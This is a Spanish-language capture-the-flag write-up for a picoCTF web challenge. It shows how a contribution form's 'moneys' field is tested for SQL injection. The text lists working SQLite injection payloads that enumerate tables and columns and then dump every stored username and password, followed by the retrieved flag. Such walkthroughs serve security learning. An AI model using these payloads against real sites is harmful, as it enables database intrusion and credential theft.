
Nos muestran un login basico y un registro. Si entramos veremos una web donde nos dejan poner un numero para contribuir con dinero. 

Si analizamos esta request con burpsuite vemos que admite estos campos en el post
```
captcha=86&moneys=100
```
Donde captcha es un campo privado que parece ser un random de dos digitos (como validacion para que no podamos mandar la misma request varias veces)
y moneys es el imput numerico.

Probamos mandar una request de forma

```
captcha=86&moneys='
```
nos da error
```
  
**Warning**: SQLite3::query(): Unable to prepare statement: 1, near "asd": syntax error in **/var/www/html/contribute.php** on line **11**  
Database error.
```

si ahora probamos
```
captcha=86&moneys='--
```

![[Pasted image 20260128132340.png]]
da un 200 y aparece vacio ahi en donde se ve la contribucion. Por ende podemos ejecutar sql.

Probamos filtrar las tablas que hay con algo del estilo
```
'||(SELECT group_concat(name, ', ') FROM sqlite_master WHERE type='table')--
```
que en el post con urlencode quedaria
```
captcha=86&moneys='||(SELECT+group_concat(name,+',+')+FROM+sqlite_master+WHERE+type%3d'table')--
```
y vemos que printea "startup_users"

Por ende podemos intentar printear las columnas de esta tabla con algo como
```
'||(SELECT group_concat(name, ', ') FROM pragma_table_info('startup_users'))--
```

Obtenemos "nameuser, wordpass, money". Ahora podemos tratar de printear todos los usuarios con algo como
```
'||(SELECT group_concat('User:' || nameuser || ' | Pass:' || wordpass || ' | $:' || money,char(10)) FROM startup_users) --
```
y con esto obtenemos
```
###### You're latest contribution: $User:admin | Pass:password | $:nameuser, wordpass, money User:ron | Pass:not_the_flag_db1d1c41 | $:nameuser, wordpass, money User:veronica | Pass:not_the_flag_de19f38f | $:nameuser, wordpass, money User:brick | Pass:not_the_flag_6d8cfc3e | $:nameuser, wordpass, money User:brian | Pass:not_the_flag_f96b8d32 | $:nameuser, wordpass, money User:champ | Pass:not_the_flag_3e25274b | $:nameuser, wordpass, money User:the_real_flag | Pass:picoCTF{1_c4nn0t_s33_y0u_58183fce} | $:nameuser, wordpass, money User:asd | Pass:asd | $:nameuser, wordpass, money
```

Alli vemos la flag picoCTF{1_c4nn0t_s33_y0u_58183fce}
